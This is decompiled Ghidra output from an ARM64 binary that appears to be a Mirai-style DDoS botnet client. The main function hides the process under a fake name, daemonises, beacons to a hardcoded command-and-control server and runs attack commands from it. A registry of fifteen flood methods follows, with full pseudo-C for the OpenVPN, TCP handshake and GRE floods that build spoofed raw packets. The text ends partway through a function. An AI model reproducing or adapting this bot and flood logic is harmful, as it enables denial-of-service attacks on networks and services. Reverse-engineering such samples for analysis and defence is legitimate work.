/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_arm64
 * Architettura: AARCH64:LE:64:v8A
 * Filtro funzioni: .*
 */

// Selezione automatica: 90 di 1102 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- release_registered_frames @ 004004a0 ----

void release_registered_frames(void)

{
  btree_destroy(&registered_frames);
  btree_destroy(registered_objects);
  in_shutdown = 1;
  return;
}

// ---- main @ 004004e0 ----

undefined8 main(int param_1,undefined8 *param_2)

{
  int iVar1;
  undefined *puVar2;
  undefined *__addr;
  undefined1 uVar3;
  undefined4 uVar4;
  int iVar5;
  __pid_t _Var6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  ulong uVar10;
  int *piVar11;
  ssize_t sVar12;
  size_t __n;
  undefined8 uVar13;
  ushort local_5d2;
  timeval local_5d0;
  undefined1 auStack_5c0 [32];
  socklen_t local_5a0;
  undefined1 local_59c;
  undefined1 local_59b;
  void *local_598;
  undefined1 local_590;
  undefined8 local_588;
  sigset_t sStack_580;
  fd_set fStack_500;
  fd_set fStack_480;
  sockaddr local_400 [64];
  
  defend_binary();
  sigemptyset(&sStack_580);
  sigaddset(&sStack_580,2);
  sigprocmask(0,&sStack_580,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  puVar2 = PTR_LOCAL_ADDR_0049fd30;
  signal(5,anti_gdb_entry);
  uVar4 = util_local_addr();
  *(undefined4 *)puVar2 = uVar4;
  *(undefined8 *)PTR_srv_addr_0049fe48 = 0xb6f0b7316000002;
  table_init();
  resolve_func = resolve_cnc_addr;
  ensure_single_instance();
  util_zero(auStack_5c0,0x20);
  if ((param_1 == 2) && (iVar5 = util_strlen(param_2[1]), iVar5 < 0x20)) {
    util_strcpy(auStack_5c0,param_2[1]);
    uVar13 = param_2[1];
    uVar4 = util_strlen(uVar13);
    util_zero(uVar13,uVar4);
  }
  util_strcpy(*param_2,"/var/Sofia");
  prctl(0xf,"/var/Sofia");
  iVar5 = util_strlen("Hello, World!");
  write(1,"Hello, World!",(long)iVar5);
  write(1,&DAT_00462f61,1);
  signal(0x11,(__sighandler_t)0x1);
  _Var6 = fork();
  if (0 < _Var6) {
    return 0;
  }
  _Var6 = setsid();
  close(0);
  close(1);
  iVar5 = close(2);
  ioctl_keepalive(iVar5);
  attack_init();
  __addr = PTR_srv_addr_0049fe48;
  iVar5 = 0;
LAB_0040068c:
  while( true ) {
    do {
      thunk_FUN_00400290(&fStack_500,0,0x80);
      thunk_FUN_00400290(&fStack_480,0,0x80);
      if (fd_ctrl != 0xffffffff) {
        fStack_500.fds_bits[(int)fd_ctrl / 0x40] = 1L << ((ulong)fd_ctrl & 0x3f);
      }
      if ((fd_serv == 0xffffffff) && (uVar7 = socket(2,1,0), fd_serv = uVar7, uVar7 != 0xffffffff))
      {
        uVar8 = fcntl(uVar7,3,0);
        fcntl(uVar7,4,(ulong)(uVar8 | 0x800));
        (*(code *)resolve_func)();
        pending_connection = '\x01';
        connect(fd_serv,(sockaddr *)__addr,0x10);
      }
      uVar10 = 1L << ((ulong)fd_serv & 0x3f);
      iVar9 = (int)fd_serv / 0x40;
      if (pending_connection == '\0') {
        fStack_500.fds_bits[iVar9] = fStack_500.fds_bits[iVar9] | uVar10;
      }
      else {
        fStack_480.fds_bits[iVar9] = fStack_480.fds_bits[iVar9] | uVar10;
      }
      local_5d0.tv_sec = 10;
      local_5d0.tv_usec = 0;
      uVar7 = fd_ctrl;
      if ((int)fd_ctrl < (int)fd_serv) {
        uVar7 = fd_serv;
      }
      iVar9 = select(uVar7 + 1,&fStack_500,&fStack_480,(fd_set *)0x0,&local_5d0);
    } while (iVar9 == -1);
    if (iVar9 == 0) {
      iVar9 = iVar5 + 1;
      local_400[0]._0_4_ = local_400[0]._0_4_ & 0xffff0000;
      iVar1 = iVar5 % 6;
      iVar5 = iVar9;
      if (iVar1 == 0) {
        send(fd_serv,local_400,2,0x4000);
      }
    }
    if ((fd_ctrl != 0xffffffff) &&
       ((1L << ((ulong)fd_ctrl & 0x3f) & fStack_500.fds_bits[(int)fd_ctrl / 0x40]) != 0)) {
      local_5a0 = 0x10;
      iVar5 = accept(fd_ctrl,local_400,&local_5a0);
      huawei_kill(iVar5);
      nvr_scanner_kill();
      attack_kill_all();
      kill(-_Var6,9);
      exit(0);
    }
    if (pending_connection == '\0') goto LAB_00400924;
    pending_connection = '\0';
    if ((1L << ((ulong)fd_serv & 0x3f) & fStack_480.fds_bits[(int)fd_serv / 0x40]) == 0) break;
    local_5a0 = 0;
    local_400[0].sa_family = 4;
    local_400[0].sa_data[0] = '\0';
    local_400[0].sa_data[1] = '\0';
    getsockopt(fd_serv,1,4,&local_5a0,(socklen_t *)local_400);
    if (local_5a0 == 0) {
      uVar3 = util_strlen(auStack_5c0);
      local_5d2 = CONCAT11(local_5d2._1_1_,uVar3);
      uVar4 = util_local_addr();
      *(undefined4 *)puVar2 = uVar4;
      send(fd_serv,&DAT_00463052,4,0x4000);
      send(fd_serv,&local_5d2,1,0x4000);
      if ((byte)local_5d2 != 0) {
        send(fd_serv,auStack_5c0,(ulong)(byte)local_5d2,0x4000);
      }
    }
    else {
      close(fd_serv);
      fd_serv = 0xffffffff;
      uVar7 = rand_next();
      sleep(uVar7 % 10 + 1);
    }
  }
  goto LAB_00400870;
LAB_00400924:
  if ((fd_serv == 0xffffffff) ||
     ((1L << ((ulong)fd_serv & 0x3f) & fStack_500.fds_bits[(int)fd_serv / 0x40]) == 0))
  goto LAB_0040068c;
  piVar11 = __errno_location();
  *piVar11 = 0;
  sVar12 = recv(fd_serv,&local_5d2,2,0x4002);
  if ((int)sVar12 != -1) {
    if ((int)sVar12 == 0) goto LAB_00400870;
    if (local_5d2 == 0) {
      recv(fd_serv,&local_5d2,2,0x4000);
      goto LAB_0040068c;
    }
    local_5d2 = local_5d2 >> 8 | local_5d2 << 8;
    if (0x400 < local_5d2) {
      close(fd_serv);
      fd_serv = 0xffffffff;
    }
    *piVar11 = 0;
    sVar12 = recv(fd_serv,local_400,(ulong)local_5d2,0x4002);
    if ((int)sVar12 != -1) {
      if ((int)sVar12 != 0) {
        recv(fd_serv,&local_5d2,2,0x4000);
        uVar7 = (uint)(local_5d2 >> 8) | (local_5d2 & 0xff00ff) << 8;
        __n = (size_t)uVar7;
        if (1 < uVar7) {
          __n = (ulong)(uVar7 - 2) & 0xffff;
        }
        local_5d2 = (ushort)__n;
        recv(fd_serv,local_400,__n,0x4000);
        iVar9 = attack_parse(local_400,local_5d2,&local_5a0);
        if (iVar9 == 0) {
          attack_start(local_5a0,local_59c,local_59b,local_598,local_590,local_588);
          free(local_598);
        }
        goto LAB_0040068c;
      }
      goto LAB_00400870;
    }
  }
  if (*piVar11 == 0xb || *piVar11 == 4) goto LAB_0040068c;
LAB_00400870:
  teardown_connection();
  goto LAB_0040068c;
}

// ---- deregister_tm_clones @ 00400be0 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 00400c10 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 00400ce0 ----

void add_attack(undefined1 param_1,undefined8 param_2)

{
  undefined8 *puVar1;
  ulong uVar2;
  
  puVar1 = (undefined8 *)calloc(1,0x10);
  *(undefined1 *)(puVar1 + 1) = param_1;
  *puVar1 = param_2;
  methods = realloc(methods,((ulong)methods_len + 1) * 8);
  uVar2 = (ulong)methods_len;
  methods_len = methods_len + 1;
  *(undefined8 **)((long)methods + uVar2 * 8) = puVar1;
  return;
}

// ---- attack_init @ 00400d48 ----

undefined8 attack_init(void)

{
  add_attack(1,PTR_attack_udp_vse_0049fbb8);
  add_attack(4,PTR_attack_udp_plain_0049fbb0);
  add_attack(9,PTR_attack_tcpstream_0049fc80);
  add_attack(2,PTR_attack_tcp_syn_0049fe90);
  add_attack(3,PTR_attack_tcp_ack_0049fc00);
  add_attack(5,PTR_attack_udphex_0049fc20);
  add_attack(6,PTR_attack_tcpsack_0049fd18);
  add_attack(10,PTR_attack_handshake_0049fce8);
  add_attack(7,PTR_attack_udprand_0049fb68);
  add_attack(8,PTR_attack_socket_0049fdc0);
  add_attack(0xb,PTR_attack_tcppsh_0049fea0);
  add_attack(0xd,PTR_attack_wraflood_0049fca0);
  add_attack(0xc,PTR_attack_udp_custom_0049fd28);
  add_attack(0xe,PTR_attack_gre_ip_0049feb8);
  add_attack(0xf,PTR_attack_udp_openvpn_0049ff30);
  return 1;
}

// ---- attack_kill_all @ 00400e48 ----

__pid_t attack_kill_all(void)

{
  __pid_t __pid;
  __pid_t *p_Var1;
  int iVar2;
  
  iVar2 = 3;
  p_Var1 = &attack_ongoing;
  do {
    __pid = *p_Var1;
    if (__pid != 0) {
      __pid = kill(__pid,9);
    }
    *p_Var1 = 0;
    iVar2 = iVar2 + -1;
    p_Var1 = p_Var1 + 1;
  } while (iVar2 != 0);
  return __pid;
}

// ---- attack_start @ 00400e84 ----

void attack_start(uint param_1,char param_2,undefined1 param_3,undefined8 param_4,undefined1 param_5
                 ,undefined8 param_6)

{
  __pid_t _Var1;
  long lVar2;
  undefined8 *puVar3;
  
  _Var1 = fork();
  *(__pid_t *)PTR_pid1_0049ff08 = _Var1;
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  *(__pid_t *)PTR_pid2_0049fd68 = _Var1;
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
    }
    else {
      lVar2 = 0;
      do {
        if ((int)(uint)methods_len <= (int)lVar2) goto LAB_00400f34;
        puVar3 = *(undefined8 **)(methods + lVar2 * 8);
        lVar2 = lVar2 + 1;
      } while (*(char *)(puVar3 + 1) != param_2);
      (*(code *)*puVar3)(param_3,param_4,param_5,param_6);
LAB_00400f34:
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 00400f6c ----

undefined8 attack_get_opt_str(byte param_1,undefined8 *param_2,char param_3,undefined8 param_4)

{
  undefined8 *puVar1;
  undefined8 *puVar2;
  
  puVar1 = param_2;
  do {
    puVar2 = puVar1;
    if (puVar2 == param_2 + (ulong)param_1 * 2) {
      return param_4;
    }
    puVar1 = puVar2 + 2;
  } while (*(char *)(puVar2 + 1) != param_3);
  return *puVar2;
}

// ---- attack_get_opt_int @ 00400fa0 ----

ulong attack_get_opt_int(void)

{
  long lVar1;
  ulong in_x3;
  
  in_x3 = in_x3 & 0xffffffff;
  lVar1 = attack_get_opt_str();
  if (lVar1 == 0) {
    in_x3 = in_x3 & 0xffffffff;
  }
  else {
    in_x3 = __isoc23_strtoll(lVar1,0,10);
  }
  return in_x3;
}

// ---- attack_get_opt_ip @ 00400fd0 ----

ulong attack_get_opt_ip(void)

{
  in_addr_t iVar1;
  char *__cp;
  ulong in_x3;
  
  in_x3 = in_x3 & 0xffffffff;
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    iVar1 = inet_addr(__cp);
    return (ulong)iVar1;
  }
  return in_x3 & 0xffffffff;
}

// ---- attack_parse @ 00401040 ----

undefined8 attack_parse(uint *param_1,uint param_2,uint *param_3)

{
  undefined1 *puVar1;
  undefined4 uVar2;
  byte bVar3;
  undefined2 *puVar4;
  void *pvVar5;
  uint uVar6;
  undefined4 *puVar7;
  uint uVar8;
  long lVar9;
  undefined1 *puVar10;
  int iVar11;
  long lVar12;
  long lVar13;
  
  if (param_2 < 4) {
    return 0xffffffff;
  }
  uVar8 = (*param_1 & 0xff00ff00) >> 8 | (*param_1 & 0xff00ff) << 8;
  *param_3 = uVar8 >> 0x10 | uVar8 << 0x10;
  if ((param_2 != 4) && (*(char *)(param_3 + 1) = (char)param_1[1], param_2 != 5)) {
    bVar3 = *(byte *)((long)param_1 + 5);
    *(byte *)((long)param_3 + 5) = bVar3;
    param_2 = param_2 - 6;
    if ((bVar3 != 0) &&
       (uVar8 = (uint)bVar3,
       (ulong)uVar8 * 5 < (ulong)param_2 || (ulong)uVar8 * 5 - (ulong)param_2 == 0)) {
      puVar4 = (undefined2 *)calloc((ulong)bVar3,0x18);
      uVar6 = 0;
      *(undefined2 **)(param_3 + 2) = puVar4;
      puVar7 = (undefined4 *)((long)param_1 + 6);
      do {
        uVar2 = *puVar7;
        uVar6 = uVar6 + 1;
        *puVar4 = 2;
        *(undefined4 *)(puVar4 + 2) = uVar2;
        *(undefined4 *)(puVar4 + 8) = uVar2;
        *(undefined1 *)(puVar4 + 10) = *(undefined1 *)(puVar7 + 1);
        puVar4 = puVar4 + 0xc;
        puVar7 = (undefined4 *)((long)puVar7 + 5);
      } while (uVar6 < uVar8);
      iVar11 = param_2 + uVar8 * -5;
      lVar9 = (ulong)(bVar3 - 1) * 5;
      if (iVar11 != 0) {
        bVar3 = *(byte *)((long)param_1 + lVar9 + 0xb);
        *(byte *)(param_3 + 4) = bVar3;
        if (bVar3 != 0) {
          iVar11 = iVar11 + -1;
          puVar10 = (undefined1 *)((long)param_1 + 6 + lVar9 + 6);
          lVar9 = 0;
          pvVar5 = calloc((ulong)bVar3,0x10);
          *(void **)(param_3 + 6) = pvVar5;
          while ((uint)lVar9 < (uint)(byte)param_3[4]) {
            if (iVar11 == 0) goto LAB_004011bc;
            lVar12 = *(long *)(param_3 + 6);
            lVar13 = lVar9 * 0x10;
            *(undefined1 *)(lVar12 + lVar9 * 0x10 + 8) = *puVar10;
            if (iVar11 == 1) goto LAB_004011bc;
            puVar1 = puVar10 + 2;
            lVar9 = lVar9 + 1;
            if (iVar11 - 2U < (uint)(byte)puVar10[1]) goto LAB_004011bc;
            uVar8 = (uint)(byte)puVar10[1];
            pvVar5 = calloc((ulong)(uVar8 + 1),1);
            *(void **)(lVar12 + lVar13) = pvVar5;
            puVar10 = puVar1 + uVar8;
            iVar11 = (iVar11 - 2U) - uVar8;
            util_memcpy(pvVar5,puVar1,uVar8);
          }
        }
        return 0;
      }
LAB_004011bc:
      free(*(void **)(param_3 + 2));
      free_opts(*(undefined8 *)(param_3 + 6),(char)param_3[4]);
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 004012a8 ----

void attack_udp_openvpn(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  ushort uVar2;
  ushort uVar3;
  uint uVar4;
  uint uVar5;
  int __fd;
  void *pvVar6;
  byte *pbVar7;
  long lVar8;
  sockaddr local_20;
  sockaddr local_10;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar6 = calloc(param_1 & 0xff,4);
  uVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  if ((short)uVar5 == -1) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = (ushort)(uVar5 >> 8) & 0xff | (ushort)((uVar5 & 0xff) << 8);
  }
  pbVar7 = (byte *)(param_2 + 0x14);
  uVar2 = (ushort)(uVar4 >> 8) & 0xff | (ushort)((uVar4 & 0xff) << 8);
  lVar8 = 0;
  while( true ) {
    if ((int)uVar1 <= (int)lVar8) {
      do {
        for (lVar8 = 0; (int)lVar8 < (int)uVar1; lVar8 = lVar8 + 1) {
          send(*(int *)((long)pvVar6 + lVar8 * 4),openvpn,0x36,0x4000);
        }
      } while( true );
    }
    __fd = socket(2,2,0);
    *(int *)((long)pvVar6 + lVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_20.sa_family = 2;
    local_20.sa_data[2] = '\0';
    local_20.sa_data[3] = '\0';
    local_20.sa_data[4] = '\0';
    local_20.sa_data[5] = '\0';
    local_20.sa_data._0_2_ = uVar3;
    bind(__fd,&local_20,0x10);
    local_10.sa_family = 2;
    uVar4 = *(uint *)(pbVar7 + -4);
    local_10.sa_data._0_2_ = uVar2;
    if (*pbVar7 < 0x20) {
      uVar4 = (uVar4 & 0xff00ff00) >> 8 | (uVar4 & 0xff00ff) << 8;
      uVar5 = rand_next();
      uVar4 = (uVar5 >> (ulong)(*pbVar7 & 0x1f)) + (uVar4 >> 0x10 | uVar4 << 0x10);
      uVar4 = (uVar4 & 0xff00ff00) >> 8 | (uVar4 & 0xff00ff) << 8;
      uVar4 = uVar4 >> 0x10 | uVar4 << 0x10;
    }
    lVar8 = lVar8 + 1;
    pbVar7 = pbVar7 + 0x18;
    local_10.sa_data._2_4_ = uVar4;
    connect(__fd,&local_10,0x10);
  }
  exit(1);
}

// ---- attack_handshake @ 0040140c ----

void attack_handshake(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined2 uVar3;
  undefined *puVar4;
  undefined4 uVar5;
  undefined1 uVar6;
  undefined1 uVar7;
  char cVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  char cVar15;
  ushort uVar16;
  ushort uVar17;
  undefined2 uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  uint uVar21;
  uint uVar22;
  void *pvVar23;
  void *pvVar24;
  time_t tVar25;
  ssize_t sVar26;
  undefined1 *puVar27;
  time_t tVar28;
  long lVar29;
  sockaddr *__addr;
  undefined1 *unaff_x22;
  void *__buf;
  int local_128 [2];
  sockaddr local_120;
  sockaddr sStack_110;
  undefined1 auStack_100 [20];
  ushort local_ec;
  uint local_e0;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar23 = calloc(param_1 & 0xff,0x10);
  pvVar24 = calloc(param_1 & 0xff,8);
  uVar6 = attack_get_opt_int(param_3,param_4,2,0);
  uVar16 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar8 = attack_get_opt_int(param_3,param_4,5,1);
  uVar17 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar9 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar11 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar12 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar13 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar14 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar15 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_128[0] = 1;
  iVar20 = setsockopt(__fd,0,3,local_128,4);
  if (iVar20 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_128[0] = 0;
  do {
    if ((int)uVar1 <= local_128[0]) {
      uVar21 = iVar19 + 0x14;
      do {
        for (local_128[0] = 0; local_128[0] < (int)uVar1; local_128[0] = local_128[0] + 1) {
          __buf = *(void **)((long)pvVar24 + (long)local_128[0] * 8);
          if (uVar16 == 0xffff) {
            uVar18 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar18;
          }
          if (cVar15 != '\0') {
            rand_str((long)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar18 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar18;
          uVar22 = *(uint *)((long)pvVar23 + (long)local_128[0] * 0x10 + 4);
          uVar2 = *(uint *)((long)pvVar23 + (long)local_128[0] * 0x10 + 8);
          *(undefined2 *)((long)__buf + 0x24) = 0;
          *(uint *)((long)pvVar23 + (long)local_128[0] * 0x10 + 4) = uVar22 + 1;
          *(uint *)((long)__buf + 0x18) =
               ((uVar22 & 0xff00ff00) >> 8 | (uVar22 & 0xff00ff) << 8) & 0xffff;
          *(uint *)((long)__buf + 0x1c) =
               ((uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8) & 0xffff;
          uVar18 = checksum_tcpudp(__buf,(long)__buf + 0x14,
                                   (ushort)(uVar21 >> 8) & 0xff | (ushort)((uVar21 & 0xff00ff) << 8)
                                   ,uVar21);
          *(undefined2 *)((long)__buf + 0x24) = uVar18;
          __addr = (sockaddr *)(param_2 + (long)local_128[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    while (iVar20 = socket(2,1,0), iVar20 != -1) {
      uVar21 = fcntl(iVar20,3,0);
      fcntl(iVar20,4,(ulong)(uVar21 | 0x800));
      local_120.sa_family = 2;
      lVar29 = param_2 + (long)local_128[0] * 0x18;
      uVar21 = *(uint *)(lVar29 + 0x10);
      if (*(byte *)(lVar29 + 0x14) < 0x20) {
        uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
        uVar22 = rand_next();
        uVar21 = (uVar22 >> (ulong)(*(byte *)(param_2 + (long)local_128[0] * 0x18 + 0x14) & 0x1f)) +
                 (uVar21 >> 0x10 | uVar21 << 0x10);
        uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
        uVar21 = uVar21 >> 0x10 | uVar21 << 0x10;
      }
      local_120.sa_data._2_4_ = uVar21;
      if (uVar17 == 0xffff) {
        local_120.sa_data._0_2_ = rand_next();
      }
      else {
        local_120.sa_data._0_2_ = uVar17 >> 8 | uVar17 << 8;
      }
      connect(iVar20,&local_120,0x10);
      tVar25 = time((time_t *)0x0);
      do {
        local_128[1] = 0x10;
        sVar26 = recvfrom(__fd,auStack_100,0x100,0x4000,&sStack_110,(socklen_t *)(local_128 + 1));
        uVar5 = local_120.sa_data._2_4_;
        uVar18 = local_120.sa_data._0_2_;
        if ((uint)sVar26 == 0xffffffff) {
          return;
        }
        if (((sStack_110.sa_data._2_4_ == local_120.sa_data._2_4_) && (0x28 < (uint)sVar26)) &&
           (local_ec == local_120.sa_data._0_2_)) {
          if (((local_e0 ^ 0xffffffff) & 0x1200) == 0) {
            lVar29 = (long)local_128[0];
            *(undefined4 *)((long)pvVar23 + lVar29 * 0x10) = local_120.sa_data._2_4_;
            uVar21 = *(uint *)(unaff_x22 + 4);
            uVar22 = *(uint *)(unaff_x22 + 8);
            *(undefined2 *)((long)pvVar23 + lVar29 * 0x10 + 0xe) = local_120.sa_data._0_2_;
            uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
            uVar21 = uVar21 >> 0x10 | uVar21 << 0x10;
            uVar22 = (uVar22 & 0xff00ff00) >> 8 | (uVar22 & 0xff00ff) << 8;
            uVar22 = uVar22 >> 0x10 | uVar22 << 0x10;
            *(uint *)((long)pvVar23 + lVar29 * 0x10 + 4) = uVar21;
            *(uint *)((long)pvVar23 + lVar29 * 0x10 + 8) = uVar22;
            uVar3 = *(undefined2 *)(unaff_x22 + 2);
            *(undefined2 *)((long)pvVar23 + lVar29 * 0x10 + 0xc) = uVar3;
            puVar27 = (undefined1 *)malloc((long)iVar19 + 0x28);
            unaff_x22 = puVar27 + 0x14;
            *(undefined1 **)((long)pvVar24 + lVar29 * 8) = puVar27;
            *puVar27 = 0x45;
            *(ushort *)(puVar27 + 2) =
                 (ushort)(iVar19 + 0x28U >> 8) & 0xff | (ushort)((iVar19 + 0x28U & 0xff00ff) << 8);
            *(ushort *)(puVar27 + 4) = uVar16 >> 8 | uVar16 << 8;
            puVar27[8] = uVar7;
            puVar27[1] = uVar6;
            if (cVar8 != '\0') {
              *(undefined2 *)(puVar27 + 6) = 0x40;
            }
            puVar27[9] = 6;
            puVar4 = PTR_LOCAL_ADDR_0049fd30;
            *(undefined2 *)(puVar27 + 0x14) = uVar3;
            *(undefined4 *)(puVar27 + 0xc) = *(undefined4 *)puVar4;
            *(undefined4 *)(puVar27 + 0x10) = uVar5;
            *(undefined2 *)(puVar27 + 0x16) = uVar18;
            *(uint *)(puVar27 + 0x18) = uVar22;
            *(uint *)(puVar27 + 0x1c) = uVar21;
            *(ushort *)(puVar27 + 0x20) = *(ushort *)(puVar27 + 0x20) & 0xee0f | 0x1180;
            uVar18 = rand_next();
            *(undefined2 *)(puVar27 + 0x22) = uVar18;
            puVar27[0x21] =
                 bVar14 & 1 | (bVar13 & 1) << 1 | (bVar12 & 1) << 2 | (bVar11 & 1) << 3 |
                 (bVar10 & 1) << 4 | (bVar9 & 1) << 5 | puVar27[0x21] & 0xc0;
            rand_str(puVar27 + 0x28,iVar19);
            goto LAB_004019b0;
          }
          if ((local_e0 & 0x500) != 0) break;
        }
        tVar28 = time((time_t *)0x0);
      } while (tVar28 - tVar25 < 0xb);
      close(iVar20);
    }
LAB_004019b0:
    local_128[0] = local_128[0] + 1;
  } while( true );
}

// ---- attack_gre_ip @ 004019f0 ----

int attack_gre_ip(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  sockaddr *__addr;
  uint uVar1;
  uint uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  char cVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  short sVar11;
  undefined2 uVar12;
  uint uVar13;
  int iVar14;
  int __fd;
  int iVar15;
  uint uVar16;
  undefined4 uVar17;
  void *pvVar18;
  long lVar19;
  undefined1 *puVar20;
  void *__buf;
  int local_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar18 = calloc(param_1 & 0xff,8);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,1);
  uVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar6 = attack_get_opt_int(param_3,param_4,1);
  cVar7 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar14 = attack_get_opt_int(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_4 = 1;
    iVar15 = setsockopt(__fd,0,3,&local_4,4);
    if (iVar15 != -1) {
      uVar2 = uVar13 & 0xffff;
      iVar15 = 0;
      while (iVar15 < (int)uVar1) {
        local_4 = iVar15;
        puVar20 = (undefined1 *)calloc(0x5e6,8);
        puVar20[1] = uVar3;
        puVar20[8] = uVar4;
        *(undefined1 **)((long)pvVar18 + (long)iVar15 * 8) = puVar20;
        *puVar20 = 0x45;
        *(ushort *)(puVar20 + 2) =
             (ushort)(uVar2 + 0x34 >> 8) & 0xff | (ushort)((uVar2 + 0x34 & 0xff00ff) << 8);
        *(ushort *)(puVar20 + 4) = uVar8 >> 8 | uVar8 << 8;
        if (cVar5 != '\0') {
          *(undefined2 *)(puVar20 + 6) = 0x40;
        }
        puVar20[9] = 0x2f;
        uVar17 = *(undefined4 *)(param_2 + (long)iVar15 * 0x18 + 0x10);
        *(int *)(puVar20 + 0xc) = iVar14;
        *(undefined4 *)(puVar20 + 0x10) = uVar17;
        *(undefined2 *)(puVar20 + 0x16) = 8;
        puVar20[0x18] = 0x45;
        *(ushort *)(puVar20 + 0x1a) =
             (ushort)(uVar2 + 0x1c >> 8) & 0xff | (ushort)((uVar2 + 0x1c & 0xff00ff) << 8);
        uVar16 = ~(uint)uVar8;
        puVar20[0x19] = uVar3;
        *(ushort *)(puVar20 + 0x1c) =
             (ushort)(uVar16 >> 8) & 0xff | (ushort)((uVar16 & 0xff00ff) << 8);
        puVar20[0x20] = uVar4;
        if (cVar5 != '\0') {
          *(undefined2 *)(puVar20 + 0x1e) = 0x40;
        }
        puVar20[0x21] = 0x11;
        iVar15 = rand_next();
        *(int *)(puVar20 + 0x24) = iVar15;
        if (cVar7 == '\0') {
          iVar15 = 0x3ff - iVar15;
        }
        else {
          iVar15 = *(int *)(puVar20 + 0x10);
        }
        *(int *)(puVar20 + 0x28) = iVar15;
        *(ushort *)(puVar20 + 0x2c) = uVar9 >> 8 | uVar9 << 8;
        *(ushort *)(puVar20 + 0x2e) = uVar10 >> 8 | uVar10 << 8;
        iVar15 = local_4 + 1;
        *(ushort *)(puVar20 + 0x30) =
             (ushort)(uVar2 + 8 >> 8) & 0xff | (ushort)((uVar2 + 8 & 0xff00ff) << 8);
      }
      do {
        for (local_4 = 0; local_4 < (int)uVar1; local_4 = local_4 + 1) {
          __buf = *(void **)((long)pvVar18 + (long)local_4 * 8);
          lVar19 = param_2 + (long)local_4 * 0x18;
          if (*(byte *)(lVar19 + 0x14) < 0x20) {
            uVar2 = *(uint *)(lVar19 + 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            uVar16 = rand_next();
            uVar2 = (uVar16 >> (ulong)(*(byte *)(param_2 + (long)local_4 * 0x18 + 0x14) & 0x1f)) +
                    (uVar2 >> 0x10 | uVar2 << 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar2 >> 0x10 | uVar2 << 0x10;
          }
          if (iVar14 == -1) {
            uVar17 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar17;
          }
          if (uVar8 == 0xffff) {
            sVar11 = rand_next();
            *(short *)((long)__buf + 4) = sVar11;
            *(short *)((long)__buf + 0x1c) = 999 - sVar11;
          }
          if (uVar9 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 0x2c) = uVar12;
          }
          if (uVar10 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 0x2e) = uVar12;
          }
          if (cVar7 == '\0') {
            uVar17 = rand_next();
          }
          else {
            uVar17 = *(undefined4 *)((long)__buf + 0x10);
          }
